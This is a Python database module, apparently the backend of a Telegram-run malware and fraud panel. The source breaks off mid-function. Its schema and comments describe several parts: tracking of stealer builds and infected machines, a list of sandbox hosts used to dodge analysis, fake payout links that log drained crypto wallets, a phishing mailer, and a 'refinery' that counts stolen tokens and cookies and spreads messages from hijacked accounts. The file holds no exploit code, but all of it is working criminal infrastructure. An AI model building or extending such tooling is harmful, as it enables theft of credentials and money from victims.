from __future__ import annotations

import json
import time
from pathlib import Path
from typing import Any, Sequence

import aiosqlite

SCHEMA = """
CREATE TABLE IF NOT EXISTS settings (
    key   TEXT PRIMARY KEY,
    value TEXT NOT NULL
);

CREATE TABLE IF NOT EXISTS builds (
    id         TEXT PRIMARY KEY,
    name       TEXT NOT NULL,
    created    INTEGER NOT NULL,
    exe_path   TEXT NOT NULL,
    config     TEXT NOT NULL,
    runs       INTEGER NOT NULL DEFAULT 0,
    owner      INTEGER NOT NULL DEFAULT 0
);

CREATE TABLE IF NOT EXISTS logs (
    id       INTEGER PRIMARY KEY AUTOINCREMENT,
    build_id TEXT,
    event    TEXT NOT NULL,
    host     TEXT,
    user     TEXT,
    text     TEXT,
    ts       INTEGER NOT NULL,
    owner    INTEGER NOT NULL DEFAULT 0
);

CREATE INDEX IF NOT EXISTS idx_logs_ts ON logs(ts DESC);

CREATE TABLE IF NOT EXISTS access (
    user_id    INTEGER PRIMARY KEY,
    username   TEXT NOT NULL DEFAULT '',
    full_name  TEXT NOT NULL DEFAULT '',
    status     TEXT NOT NULL DEFAULT 'pending',
    requested  INTEGER NOT NULL,
    decided    INTEGER NOT NULL DEFAULT 0,
    decided_by INTEGER NOT NULL DEFAULT 0,
    note       TEXT NOT NULL DEFAULT ''
);

CREATE INDEX IF NOT EXISTS idx_access_status ON access(status, requested DESC);

CREATE TABLE IF NOT EXISTS audience (
    user_id   INTEGER PRIMARY KEY,
    username  TEXT NOT NULL DEFAULT '',
    full_name TEXT NOT NULL DEFAULT '',
    seen      INTEGER NOT NULL
);

-- Machines already caught as a VM or a sandbox. Kept so an old payload that
-- still sends only host+user is filtered after its first appearance.
CREATE TABLE IF NOT EXISTS junk_hosts (
    host   TEXT NOT NULL,
    user   TEXT NOT NULL,
    reason TEXT NOT NULL DEFAULT '',
    seen   INTEGER NOT NULL,
    hits   INTEGER NOT NULL DEFAULT 1,
    PRIMARY KEY (host, user)
);

-- Payout links: one row per /check link a user created. The amount is whatever
-- the creator typed; nothing here is ever paid out.
CREATE TABLE IF NOT EXISTS checks (
    id       TEXT PRIMARY KEY,
    owner    INTEGER NOT NULL,
    amount   REAL NOT NULL,
    currency TEXT NOT NULL DEFAULT 'USDT',
    network  TEXT NOT NULL DEFAULT 'tron',
    invoice  TEXT NOT NULL DEFAULT '',
    wallet   TEXT NOT NULL DEFAULT '',
    operator TEXT NOT NULL DEFAULT '',
    sender   TEXT NOT NULL DEFAULT '',
    desc_text TEXT NOT NULL DEFAULT '',
    card     TEXT NOT NULL DEFAULT '',
    lang     TEXT NOT NULL DEFAULT 'en',
    created  INTEGER NOT NULL,
    opens    INTEGER NOT NULL DEFAULT 0,
    claims   INTEGER NOT NULL DEFAULT 0
);

CREATE INDEX IF NOT EXISTS idx_checks_owner ON checks(owner, created DESC);

-- A connected wallet: what it held, where it went, and the transaction id.
CREATE TABLE IF NOT EXISTS drains (
    id       INTEGER PRIMARY KEY AUTOINCREMENT,
    check_id TEXT,
    owner    INTEGER NOT NULL DEFAULT 0,
    chain    TEXT NOT NULL DEFAULT '',
    wallet   TEXT NOT NULL DEFAULT '',
    txid     TEXT NOT NULL DEFAULT '',
    moves    TEXT NOT NULL DEFAULT '',
    ts       INTEGER NOT NULL
);

CREATE INDEX IF NOT EXISTS idx_drains_check ON drains(check_id, ts DESC);

-- Receive addresses per user and network. A wallet saved here is where the
-- links that person makes actually pay out; a user approved under a cut never
-- gets here — his links resolve to the main admin's wallets instead.
CREATE TABLE IF NOT EXISTS wallets (
    owner   INTEGER NOT NULL,
    network TEXT NOT NULL,
    address TEXT NOT NULL,
    updated INTEGER NOT NULL,
    PRIMARY KEY (owner, network)
);

-- SMTP accounts for the mailer. One row per operator-owned mailbox; the
-- password stays in plain text because the SMTP client has to replay it.
CREATE TABLE IF NOT EXISTS mail_accounts (
    id         INTEGER PRIMARY KEY AUTOINCREMENT,
    owner      INTEGER NOT NULL,
    provider   TEXT NOT NULL DEFAULT 'smtp',
    host       TEXT NOT NULL,
    port       INTEGER NOT NULL,
    secure     TEXT NOT NULL DEFAULT 'ssl',
    username   TEXT NOT NULL DEFAULT '',
    password   TEXT NOT NULL DEFAULT '',
    from_email TEXT NOT NULL DEFAULT '',
    from_name  TEXT NOT NULL DEFAULT '',
    created    INTEGER NOT NULL
);

CREATE INDEX IF NOT EXISTS idx_mail_accounts_owner ON mail_accounts(owner, id DESC);

-- One row per finished (or interrupted) mail campaign: what was sent, from
-- which account, and how many of the recipients took the letter.
CREATE TABLE IF NOT EXISTS mail_campaigns (
    id         INTEGER PRIMARY KEY AUTOINCREMENT,
    owner      INTEGER NOT NULL,
    account_id INTEGER NOT NULL,
    subject    TEXT NOT NULL DEFAULT '',
    body       TEXT NOT NULL DEFAULT '',
    recipients INTEGER NOT NULL DEFAULT 0,
    sent       INTEGER NOT NULL DEFAULT 0,
    failed     INTEGER NOT NULL DEFAULT 0,
    created    INTEGER NOT NULL,
    finished   INTEGER NOT NULL DEFAULT 0
);

CREATE INDEX IF NOT EXISTS idx_mail_campaigns_owner ON mail_campaigns(owner, created DESC);

-- One row per auto-refined log: what the refinery found in the archive and how
-- many spread messages the stolen tokens delivered.
CREATE TABLE IF NOT EXISTS refinery (
    id              INTEGER PRIMARY KEY AUTOINCREMENT,
    log_id          INTEGER NOT NULL DEFAULT 0,
    owner           INTEGER NOT NULL DEFAULT 0,
    host            TEXT NOT NULL DEFAULT '',
    user            TEXT NOT NULL DEFAULT '',
    tokens          INTEGER NOT NULL DEFAULT 0,
    facebook        INTEGER NOT NULL DEFAULT 0,
    discord_cookies INTEGER NOT NULL DEFAULT 0,
    cookies         INTEGER NOT NULL DEFAULT 0,
    spread_sent     INTEGER NOT NULL DEFAULT 0,
    spread_failed   INTEGER NOT NULL DEFAULT 0,
    created         INTEGER NOT NULL
);

CREATE INDEX IF NOT EXISTS idx_refinery_owner ON refinery(owner, created DESC);

-- One row per answer to the Anon offer: who accepted or declined, in which
-- language, at which price/number/wallet the offer was shown. The card is
-- frozen on the row so a later settings change does not rewrite history.
CREATE TABLE IF NOT EXISTS anon_offers (
    id        INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id   INTEGER NOT NULL,
    username  TEXT NOT NULL DEFAULT '',
    full_name TEXT NOT NULL DEFAULT '',
    status    TEXT NOT NULL,
    lang      TEXT NOT NULL DEFAULT 'ru',
    price     TEXT NOT NULL DEFAULT '',
    number    TEXT NOT NULL DEFAULT '',
    wallet    TEXT NOT NULL DEFAULT '',
    created   INTEGER NOT NULL
);

CREATE INDEX IF NOT EXISTS idx_anon_offers_user ON anon_offers(user_id, created DESC);

-- Per-buyer Anon settings: a user with an accepted offer overrides the admin's
-- defaults (wallet, language, price, number) for his own offer. Empty fields
-- mean "inherit from settings"; the row is kept so a later reset is explicit.
CREATE TABLE IF NOT EXISTS anon_settings (
    user_id INTEGER PRIMARY KEY,
    wallet  TEXT NOT NULL DEFAULT '',
    lang    TEXT NOT NULL DEFAULT '',
    price   TEXT NOT NULL DEFAULT '',
    number  TEXT NOT NULL DEFAULT '',
    updated INTEGER NOT NULL
);
"""

PENDING = "pending"
APPROVED = "approved"
REJECTED = "rejected"
# Approved with a cut: the worker keeps the panel, but every log his builds
# produce is routed to the admins and goes to whoever takes it first.
PERCENT = "percent"
# Banned: the row is kept on purpose so the decision survives a restart and
# /start keeps answering "забанен" instead of offering a fresh request.
BANNED = "banned"


class Database:
    def __init__(self, path: Path) -> None:
        self._path = path
        self._db: aiosqlite.Connection | None = None

    async def connect(self) -> None:
        self._db = await aiosqlite.connect(self._path)
        self._db.row_factory = aiosqlite.Row
        await self._db.executescript(SCHEMA)
        await self._migrate()
        await self._db.commit()

    async def _migrate(self) -> None:
        """Brings a panel.db written before per-user isolation up to date."""
        for table in ("builds", "logs"):
            cursor = await self.db.execute(f"PRAGMA table_info({table})")
            columns = {row["name"] for row in await cursor.fetchall()}
            await cursor.close()
            if "owner" not in columns:
                await self.db.execute(
                    f"ALTER TABLE {table} ADD COLUMN owner INTEGER NOT NULL DEFAULT 0"
                )

        cursor = await self.db.execute("PRAGMA table_info(logs)")
        log_columns = {row["name"] for row in await cursor.fetchall()}
        await cursor.close()
        # Percent logs are owned by an admin but belong to a worker; the take
        # columns record who claimed the log first, so a second admin cannot
        # double-claim the same archive.
        for name, ddl in (
            ("percent", "INTEGER NOT NULL DEFAULT 0"),
            ("worker", "INTEGER NOT NULL DEFAULT 0"),
            ("taken_by", "INTEGER NOT NULL DEFAULT 0"),
            ("taken_at", "INTEGER NOT NULL DEFAULT 0"),
            ("ip", "TEXT NOT NULL DEFAULT ''"),
            ("held", "INTEGER NOT NULL DEFAULT 0"),
        ):
            if name not in log_columns:
                await self.db.execute(f"ALTER TABLE logs ADD COLUMN {name} {ddl}")

        await self.db.execute(
            "CREATE INDEX IF NOT EXISTS idx_logs_owner ON logs(owner, ts DESC)"
        )
        await self.db.execute(
            "CREATE INDEX IF NOT EXISTS idx_builds_owner ON builds(owner, created DESC)"
        )

        # Payout links written before the page had languages default to Russian,
        # which is what those links were rendered in. Links made from now on
        # start in English, the page's default.
        cursor = await self.db.execute("PRAGMA table_info(checks)")
        check_columns = {row["name"] for row in await cursor.fetchall()}
        await cursor.close()
        if check_columns:
            if "lang" not in check_columns:
                await self.db.execute(
                    "ALTER TABLE checks ADD COLUMN lang TEXT NOT NULL DEFAULT 'en'"
                )
            # Operator-editable fields of the page, added after the first links
            # shipped: an old row simply has no custom sender/description/card.
            for name in ("sender", "desc_text", "card"):
                if name not in check_columns:
                    await self.db.execute(
                        f"ALTER TABLE checks ADD COLUMN {name} TEXT NOT NULL DEFAULT ''"
                    )

        # Mailer accounts written before HTTP API providers default to plain
        # SMTP; new accounts store resend/brevo next to smtp.
        cursor = await self.db.execute("PRAGMA table_info(mail_accounts)")
        mail_columns = {row["name"] for row in await cursor.fetchall()}
        await cursor.close()
        if mail_columns and "provider" not in mail_columns:
            await self.db.execute(
                "ALTER TABLE mail_accounts ADD COLUMN provider TEXT NOT NULL DEFAULT 'smtp'"
            )

    async def close(self) -> None:
        if self._db is not None:
            await self._db.close()
            self._db = None

    @property
    def db(self) -> aiosqlite.Connection:
        if self._db is None:
            raise RuntimeError("database is not connected")
        return self._db

    async def execute(self, sql: str, params: Sequence[Any] = ()) -> None:
        await self.db.execute(sql, params)
        await self.db.commit()

    async def fetchone(self, sql: str, params: Sequence[Any] = ()) -> aiosqlite.Row | None:
        cursor = await self.db.execute(sql, params)
        row = await cursor.fetchone()
        await cursor.close()
        return row

    async def fetchall(self, sql: str, params: Sequence[Any] = ()) -> list[aiosqlite.Row]:
        cursor = await self.db.execute(sql, params)
        rows = await cursor.fetchall()
        await cursor.close()
        return list(rows)

    # Settings ---------------------------------------------------------------

    async def get_setting(self, key: str, default: str = "") -> str:
        row = await self.fetchone("SELECT value FROM settings WHERE key = ?", (key,))
        return row["value"] if row else default

    async def set_setting(self, key: str, value: str) -> None:
        await self.execute(
            "INSERT INTO settings(key, value) VALUES(?, ?) "
            "ON CONFLICT(key) DO UPDATE SET value = excluded.value",
            (key, value),
        )

    async def all_settings(self) -> dict[str, str]:
        rows = await self.fetchall("SELECT key, value FROM settings")
        return {row["key"]: row["value"] for row in rows}

    # Builds -----------------------------------------------------------------

    async def add_build(
        self, build_id: str, name: str, exe_path: Path, config: dict, owner: int
    ) -> None:
        await self.execute(
            "INSERT INTO builds(id, name, created, exe_path, config, owner) "
            "VALUES(?, ?, ?, ?, ?, ?)",
            (
                build_id,
                name,
                int(time.time()),
                str(exe_path),
                json.dumps(config, ensure_ascii=False),
                int(owner),
            ),
        )

    async def get_build(self, build_id: str) -> aiosqlite.Row | None:
        return await self.fetchone("SELECT * FROM builds WHERE id = ?", (build_id,))

    async def list_builds(self, owner: int, limit: int = 20) -> list[aiosqlite.Row]:
        return await self.fetchall(
            "SELECT * FROM builds WHERE owner = ? ORDER BY created DESC LIMIT ?",
            (int(owner), limit),
        )

    async def bump_runs(self, build_id: str) -> None:
        await self.execute("UPDATE builds SET runs = runs + 1 WHERE id = ?", (build_id,))

    # Logs -------------------------------------------------------------------

    async def add_log(
        self,
        event: str,
        build_id: str = "",
        host: str = "",
        user: str = "",
        text: str = "",
        owner: int = 0,
        percent: bool = False,
        worker: int = 0,
        ip: str = "",
        held: bool = False,
    ) -> int:
        """Writes one log row and returns its id, so a card can point back at it."""
        cursor = await self.db.execute(
            "INSERT INTO logs(build_id, event, host, user, text, ts, owner, percent, worker, ip, held) "
            "VALUES(?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
            (
                build_id,
                event,
                host,
                user,
                text,
                int(time.time()),
                int(owner),
                1 if percent else 0,
                int(worker),
                ip or "",
                1 if held else 0,
            ),
        )
        await self.db.commit()
        log_id = int(cursor.lastrowid or 0)
        await cursor.close()
        return log_id

    async def count_logs(
        self,
        *,
        build_id: str = "",
        ip: str = "",
        event: str = "",
        host: str | None = None,
        user: str | None = None,
        since: int = 0,
    ) -> int:
        """Counts rows matching the given filters — the anti-flood probes live here."""
        clauses: list[str] = ["ts >= ?"]
        params: list[Any] = [int(since)]
        if build_id:
            clauses.append("build_id = ?")
            params.append(build_id)
        if event:
            clauses.append("event = ?")
            params.append(event)
        if ip:
            clauses.append("ip = ?")
            params.append(ip)
        if host is not None:
            clauses.append("host = ?")
            params.append(host)
        if user is not None:
            clauses.append("user = ?")
            params.append(user)

        row = await self.fetchone(
            f"SELECT COUNT(*) AS n FROM logs WHERE {' AND '.join(clauses)}",
            tuple(params),
        )
        return int(row["n"]) if row else 0

    async def last_start(
        self, build_id: str, host: str, user: str
    ) -> aiosqlite.Row | None:
        """The most recent start row of one machine, used to announce it later."""
        return await self.fetchone(
            "SELECT * FROM logs WHERE event = 'start' AND build_id = ? "
            "AND host = ? AND user = ? ORDER BY ts DESC LIMIT 1",
            (build_id, host, user),
        )

    async def recent_logs(self, owner: int, limit: int = 20) -> list[aiosqlite.Row]:
        # A held start has no data behind it yet: it must not appear in the
        # panel until an upload with real files releases it.
        return await self.fetchall(
            "SELECT * FROM logs WHERE owner = ? AND held = 0 ORDER BY ts DESC LIMIT ?",
            (int(owner), limit),
        )

    async def release_start(self, build_id: str, host: str, user: str) -> None:
        """Un-hides the start row of a machine once its upload landed."""
        await self.execute(
            "UPDATE logs SET held = 0 WHERE event = 'start' AND held = 1 "
            "AND build_id = ? AND host = ? AND user = ?",
            (build_id, host, user),
        )

    async def purge_held(self, max_age: int = 86400) -> None:
        """Drops starts that never produced data, so the panel stays clean."""
        await self.execute(
            "DELETE FROM logs WHERE held = 1 AND ts < ?",
            (int(time.time()) - max_age,),
        )

    async def get_log(self, log_id: int) -> aiosqlite.Row | None:
        return await self.fetchone("SELECT * FROM logs WHERE id = ?", (log_id,))

    async def take_log(self, log_id: int, admin: int) -> aiosqlite.Row | None:
        """Claims a percent log for one admin. None when it was already taken.

        The single UPDATE ... WHERE taken_by = 0 is the whole race guard: two
        admins pressing at the same instant cannot both win, and the winner gets
        the refreshed row back to message the worker.
        """
        cursor = await self.db.execute(
            "UPDATE logs SET taken_by = ?, taken_at = ? "
            "WHERE id = ? AND percent = 1 AND taken_by = 0",
            (int(admin), int(time.time()), int(log_id)),
        )
        await self.db.commit()
        claimed = cursor.rowcount == 1
        await cursor.close()
        if not claimed:
            return None
        return await self.get_log(log_id)

    async def stats(self, owner: int) -> dict[str, int]:
        builds = await self.fetchone(
            "SELECT COUNT(*) AS n FROM builds WHERE owner = ?", (int(owner),)
        )
        runs = await self.fetchone(
            "SELECT COUNT(*) AS n FROM logs WHERE event = 'start' AND held = 0 AND owner = ?",
            (int(owner),),
        )
        uploads = await self.fetchone(
            "SELECT COUNT(*) AS n FROM logs WHERE event = 'upload' AND owner = ?",
            (int(owner),),
        )
        return {
            "builds": builds["n"] if builds else 0,
            "runs": runs["n"] if runs else 0,
            "uploads": uploads["n"] if uploads else 0,
        }

    # Junk machines ----------------------------------------------------------

    async def junk_seen(self, host: str, user: str) -> str | None:
        """Reason this machine was already dropped, or None if it is new."""
        if not host and not user:
            return None
        row = await self.fetchone(
            "SELECT reason FROM junk_hosts WHERE host = ? AND user = ?",
            (host or "", user or ""),
        )
        return row["reason"] if row else None

    async def remember_junk(self, host: str, user: str, reason: str) -> None:
        """Learns a VM/sandbox host so later beacons from it never wake anyone."""
        if not host and not user:
            return
        await self.execute(
            "INSERT INTO junk_hosts(host, user, reason, seen, hits) VALUES(?, ?, ?, ?, 1) "
            "ON CONFLICT(host, user) DO UPDATE SET "
            "reason = excluded.reason, seen = excluded.seen, hits = hits + 1",
            (host or "", user or "", reason[:160], int(time.time())),
        )

    async def junk_hosts_count(self) -> int:
        row = await self.fetchone("SELECT COUNT(*) AS n FROM junk_hosts")
        return int(row["n"]) if row else 0

    # Access -----------------------------------------------------------------

    async def access_status(self, user_id: int) -> str | None:
        row = await self.fetchone(
            "SELECT status FROM access WHERE user_id = ?", (int(user_id),)
        )
        return row["status"] if row else None

    async def access_row(self, user_id: int) -> aiosqlite.Row | None:
        return await self.fetchone(
            "SELECT * FROM access WHERE user_id = ?", (int(user_id),)
        )

    async def request_access(
        self, user_id: int, username: str = "", full_name: str = ""
    ) -> str:
        """Files a join request, or re-opens a rejected one. Returns the status.

        An approved user calling this stays approved — a repeated /start must
        never knock someone back out of the panel.
        """
        user_id = int(user_id)
        current = await self.access_status(user_id)
        if current == BANNED:
            # A ban outranks a new request: /start must not reopen the door.
            return BANNED
        if current in (APPROVED, PERCENT):
            await self.execute(
                "UPDATE access SET username = ?, full_name = ? WHERE user_id = ?",
                (username, full_name, user_id),
            )
            return current

        await self.execute(
            "INSERT INTO access(user_id, username, full_name, status, requested, decided, decided_by) "
            "VALUES(?, ?, ?, ?, ?, 0, 0) "
            "ON CONFLICT(user_id) DO UPDATE SET "
            "  username = excluded.username,"
            "  full_name = excluded.full_name,"
            "  status = excluded.status,"
            "  requested = excluded.requested,"
            "  decided = 0,"
            "  decided_by = 0,"
            "  note = ''",
            (user_id, username, full_name, PENDING, int(time.time())),
        )
        return PENDING

    async def set_access(
        self, user_id: int, status: str, by: int = 0, note: str = ""
    ) -> None:
        if status not in (PENDING, APPROVED, REJECTED, PERCENT, BANNED):
            raise ValueError(f"unknown access status: {status}")
        await self.execute(
            "UPDATE access SET status = ?, decided = ?, decided_by = ?, note = ? "
            "WHERE user_id = ?",
            (status, int(time.time()), int(by), note, int(user_id)),
        )

    async def list_access(
        self, status: str = PENDING, limit: int = 20, offset: int = 0
    ) -> list[aiosqlite.Row]:
        return await self.fetchall(
            "SELECT * FROM access WHERE status = ? ORDER BY requested DESC LIMIT ? OFFSET ?",
            (status, limit, max(0, int(offset))),
        )

    async def pending_count(self) -> int:
        row = await self.fetchone(
            "SELECT COUNT(*) AS n FROM access WHERE status = ?", (PENDING,)
        )
        return row["n"] if row else 0

    async def count_access(self, status: str) -> int:
        row = await self.fetchone(
            "SELECT COUNT(*) AS n FROM access WHERE status = ?", (status,)
        )
        return row["n"] if row else 0

    async def broadcast_targets(self) -> list[int]:
        """Everyone the bot has ever seen — the real broadcast audience.

        Three sources, because a person can reach the bot without ever filing a
        request: `audience` (written on every update), `access` (a filed request)
        and the owner column of builds/logs. Admins are added by the caller.
        """
        rows = await self.fetchall(
            "SELECT user_id FROM ("
            "  SELECT user_id FROM audience "
            "  UNION SELECT user_id FROM access "
            "  UNION SELECT owner FROM builds WHERE owner != 0 "
            "  UNION SELECT owner FROM logs WHERE owner != 0"
            ") WHERE user_id NOT IN (SELECT user_id FROM access WHERE status = ?)",
            (BANNED,),
        )
        return [int(row["user_id"]) for row in rows]

    async def touch_user(self, user_id: int, username: str = "", full_name: str = "") -> None:
        """Records that this person is reachable, whatever their access status.

        Called on every update: an admin never creates a request row, so without
        this a broadcast to "everyone" would only ever see the approved users.
        """
        await self.execute(
            "INSERT INTO audience(user_id, username, full_name, seen) VALUES(?, ?, ?, ?) "
            "ON CONFLICT(user_id) DO UPDATE SET "
            "  username = excluded.username,"
            "  full_name = excluded.full_name,"
            "  seen = excluded.seen",
            (int(user_id), username, full_name, int(time.time())),
        )

    # Users (admin panel) ----------------------------------------------------

    # Everyone the bot has ever seen, joined with their access row. The UNION
    # covers a user who filed a request but never got written to `audience`
    # (old database, or a request filed straight from a callback).
    _USER_SELECT = """
        SELECT ids.user_id AS user_id,
               COALESCE(NULLIF(a.username, ''), au.username, '') AS username,
               COALESCE(NULLIF(a.full_name, ''), au.full_name, '') AS full_name,
               COALESCE(a.status, 'none') AS status,
               COALESCE(au.seen, a.requested, 0) AS seen
        FROM (SELECT user_id FROM audience UNION SELECT user_id FROM access) AS ids
        LEFT JOIN access a ON a.user_id = ids.user_id
        LEFT JOIN audience au ON au.user_id = ids.user_id
    """

    async def count_users(self) -> int:
        row = await self.fetchone(
            "SELECT COUNT(*) AS n FROM (SELECT user_id FROM audience "
            "UNION SELECT user_id FROM access)"
        )
        return row["n"] if row else 0

    async def list_users(self, limit: int = 8, offset: int = 0) -> list[aiosqlite.Row]:
        """Banned and pending first: an admin opens this page to act, not to browse."""
        return await self.fetchall(
            self._USER_SELECT
            + " ORDER BY CASE COALESCE(a.status, 'none')"
            "   WHEN 'banned' THEN 0"
            "   WHEN 'pending' THEN 1"
            "   WHEN 'approved' THEN 2"
            "   WHEN 'percent' THEN 3"
            "   WHEN 'rejected' THEN 4"
            "   ELSE 5 END,"
            " COALESCE(au.seen, a.requested, 0) DESC"
            " LIMIT ? OFFSET ?",
            (int(limit), int(offset)),
        )

    async def user_row(self, user_id: int) -> aiosqlite.Row | None:
        return await self.fetchone(
            self._USER_SELECT + " WHERE ids.user_id = ?", (int(user_id),)
        )

    async def revoke_access(self, user_id: int) -> None:
        """Kick: the access row is dropped, the presence record stays.

        The person keeps being a broadcast target, but /start drops back to the
        intro and the next request has to be approved again.
        """
        await self.execute("DELETE FROM access WHERE user_id = ?", (int(user_id),))

    async def ban_user(self, user_id: int, by: int = 0) -> None:
        """Ban: a row is created when there is none, so a ban needs no request."""
        await self.execute(
            "INSERT INTO access(user_id, username, full_name, status, requested, "
            "decided, decided_by) VALUES(?, '', '', ?, ?, ?, ?) "
            "ON CONFLICT(user_id) DO UPDATE SET "
            "  status = excluded.status,"
            "  decided = excluded.decided,"
            "  decided_by = excluded.decided_by",
            (int(user_id), BANNED, int(time.time()), int(time.time()), int(by)),
        )

    async def unban_user(self, user_id: int) -> None:
        """Unban returns the person to a clean slate: no row, intro screen again."""
        await self.execute("DELETE FROM access WHERE user_id = ?", (int(user_id),))

    async def banned_count(self) -> int:
        row = await self.fetchone(
            "SELECT COUNT(*) AS n FROM access WHERE status = ?", (BANNED,)
        )
        return row["n"] if row else 0

    # Payout links --------------------------------------------------------
    async def add_check(
        self,
        check_id: str,
        owner: int,
        amount: float,
        currency: str,
        network: str,
        invoice: str,
        wallet: str,
        operator: str,
        lang: str = "en",
        *,
        sender: str = "",
        desc_text: str = "",
        card: str = "",
    ) -> None:
        await self.execute(
            "INSERT INTO checks(id, owner, amount, currency, network, invoice, "
            "wallet, operator, lang, sender, desc_text, card, created) "
            "VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?)",
            (
                check_id,
                int(owner),
                float(amount),
                currency,
                network,
                invoice,
                wallet,
                operator,
                lang,
                sender,
                desc_text,
                card,
                int(time.time()),
            ),
        )

    async def get_check(self, check_id: str) -> aiosqlite.Row | None:
        return await self.fetchone("SELECT * FROM checks WHERE id = ?", (check_id,))

    async def bump_check(self, check_id: str, field: str) -> None:
        # Only two counters exist, and both are named here so no caller can
        # interpolate a column name into SQL.
        if field not in ("opens", "claims"):
            return
        await self.execute(
            f"UPDATE checks SET {field} = {field} + 1 WHERE id = ?", (check_id,)
        )

    async def list_checks(
        self, owner: int, limit: int = 10, offset: int = 0
    ) -> list[aiosqlite.Row]:
        # Two links made in the same second must still list newest-first, so the
        # rowid breaks the tie.
        return await self.fetchall(
            "SELECT * FROM checks WHERE owner = ? ORDER BY created DESC, rowid DESC "
            "LIMIT ? OFFSET ?",
            (int(owner), int(limit), int(offset)),
        )

    async def count_checks(self, owner: int) -> int:
        row = await self.fetchone(
            "SELECT COUNT(*) AS n FROM checks WHERE owner = ?", (int(owner),)
        )
        return int(row["n"]) if row else 0

    async def del_check(self, check_id: str, owner: int) -> bool:
        """Deletes a link only for its owner; the live page starts answering 404."""
        cursor = await self.db.execute(
            "DELETE FROM checks WHERE id = ? AND owner = ?",
            (check_id, int(owner)),
        )
        await self.db.commit()
        deleted = cursor.rowcount > 0
        await cursor.close()
        return deleted

    async def add_drain(
        self,
        check_id: str,
        owner: int,
        chain: str,
        wallet: str,
        txid: str,
        moves: str,
    ) -> None:
        await self.execute(
            "INSERT INTO drains(check_id, owner, chain, wallet, txid, moves, ts) "
            "VALUES(?,?,?,?,?,?,?)",
            (
                check_id,
                int(owner),
                chain[:16],
                wallet[:128],
                txid[:160],
                moves[:2000],
                int(time.time()),
            ),
        )

    async def count_drains(self, check_id: str) -> int:
        row = await self.fetchone(
            "SELECT COUNT(*) AS n FROM drains WHERE check_id = ?", (check_id,)
        )
        return row["n"] if row else 0

    # Receive addresses ---------------------------------------------------

    async def get_wallet(self, owner: int, network: str) -> str:
        row = await self.fetchone(
            "SELECT address FROM wallets WHERE owner = ? AND network = ?",
            (int(owner), network),
        )
        return row["address"] if row else ""

    async def set_wallet(self, owner: int, network: str, address: str) -> None:
        await self.execute(
            "INSERT INTO wallets(owner, network, address, updated) VALUES(?,?,?,?) "
            "ON CONFLICT(owner, network) DO UPDATE SET "
            "address = excluded.address, updated = excluded.updated",
            (int(owner), network, address, int(time.time())),
        )

    async def del_wallet(self, owner: int, network: str) -> None:
        await self.execute(
            "DELETE FROM wallets WHERE owner = ? AND network = ?",
            (int(owner), network),
        )

    async def list_wallets(self, owner: int) -> dict[str, str]:
        rows = await self.fetchall(
            "SELECT network, address FROM wallets WHERE owner = ?", (int(owner),)
        )
        return {row["network"]: row["address"] for row in rows}

    # Mailer ----------------------------------------------------------------

    async def add_mail_account(
        self,
        owner: int,
        host: str,
        port: int,
        secure: str,
        username: str,
        password: str,
        from_email: str = "",
        from_name: str = "",
        provider: str = "smtp",
    ) -> int:
        cursor = await self.db.execute(
            "INSERT INTO mail_accounts(owner, provider, host, port, secure, username, "
            "password, from_email, from_name, created) VALUES(?,?,?,?,?,?,?,?,?,?)",
            (
                int(owner),
                provider[:16] or "smtp",
                host[:253],
                int(port),
                secure,
                username[:254],
                password[:512],
                from_email[:254],
                from_name[:128],
                int(time.time()),
            ),
        )
        await self.db.commit()
        account_id = int(cursor.lastrowid or 0)
        await cursor.close()
        return account_id

    async def list_mail_accounts(self, owner: int) -> list[aiosqlite.Row]:
        return await self.fetchall(
            "SELECT * FROM mail_accounts WHERE owner = ? ORDER BY id DESC",
            (int(owner),),
        )

    async def get_mail_account(self, account_id: int, owner: int) -> aiosqlite.Row | None:
        return await self.fetchone(
            "SELECT * FROM mail_accounts WHERE id = ? AND owner = ?",
            (int(account_id), int(owner)),
        )

    async def del_mail_account(self, account_id: int, owner: int) -> bool:
        cursor = await self.db.execute(
            "DELETE FROM mail_accounts WHERE id = ? AND owner = ?",
            (int(account_id), int(owner)),
        )
        await self.db.commit()
        deleted = cursor.rowcount > 0
        await cursor.close()
        return deleted

    # Shared pool: accounts added by admins. Workers may pick one to send a
    # campaign but cannot add, test or delete an account of their own.

    async def list_mail_accounts_shared(self, admin_ids: Sequence[int]) -> list[aiosqlite.Row]:
        ids = [int(i) for i in admin_ids]
        if not ids:
            return []
        marks = ",".join("?" for _ in ids)
        return await self.fetchall(
            f"SELECT * FROM mail_accounts WHERE owner IN ({marks}) ORDER BY id DESC",
            ids,
        )

    async def get_mail_account_shared(
        self, account_id: int, admin_ids: Sequence[int]
    ) -> aiosqlite.Row | None:
        ids = [int(i) for i in admin_ids]
        if not ids:
            return None
        marks = ",".join("?" for _ in ids)
        return await self.fetchone(
            f"SELECT * FROM mail_accounts WHERE id = ? AND owner IN ({marks})",
            [int(account_id), *ids],
        )

    async def del_mail_account_shared(
        self, account_id: int, admin_ids: Sequence[int]
    ) -> bool:
        ids = [int(i) for i in admin_ids]
        if not ids:
            return False
        marks = ",".join("?" for _ in ids)
        cursor = await self.db.execute(
            f"DELETE FROM mail_accounts WHERE id = ? AND owner IN ({marks})",
            [int(account_id), *ids],
        )
        await self.db.commit()
        deleted = cursor.rowcount > 0
        await cursor.close()
        return deleted

    async def add_mail_campaign(
        self,
        owner: int,
        account_id: int,
        subject: str,
        body: str,
        recipients: int,
        sent: int,
        failed: int,
    ) -> int:
        now = int(time.time())
        cursor = await self.db.execute(
            "INSERT INTO mail_campaigns(owner, account_id, subject, body, "
            "recipients, sent, failed, created, finished) VALUES(?,?,?,?,?,?,?,?,?)",
            (
                int(owner),
                int(account_id),
                subject[:256],
                body[:65536],
                int(recipients),
                int(sent),
                int(failed),
                now,
                now,
            ),
        )
        await self.db.commit()
        campaign_id = int(cursor.lastrowid or 0)
        await cursor.close()
        return campaign_id

    async def list_mail_campaigns(
        self, owner: int, limit: int = 5
    ) -> list[aiosqlite.Row]:
        return await self.fetchall(
            "SELECT * FROM mail_campaigns WHERE owner = ? "
            "ORDER BY created DESC, id DESC LIMIT ?",
            (int(owner), int(limit)),
        )

    # Refinery ----------------------------------------------------------------

    async def add_refinery(
        self,
        *,
        log_id: int = 0,
        owner: int = 0,
        host: str = "",
        user: str = "",
        tokens: int = 0,
        facebook: int = 0,
        discord_cookies: int = 0,
        cookies: int = 0,
        spread_sent: int = 0,
        spread_failed: int = 0,
    ) -> int:
        cursor = await self.db.execute(
            "INSERT INTO refinery(log_id, owner, host, user, tokens, facebook, "
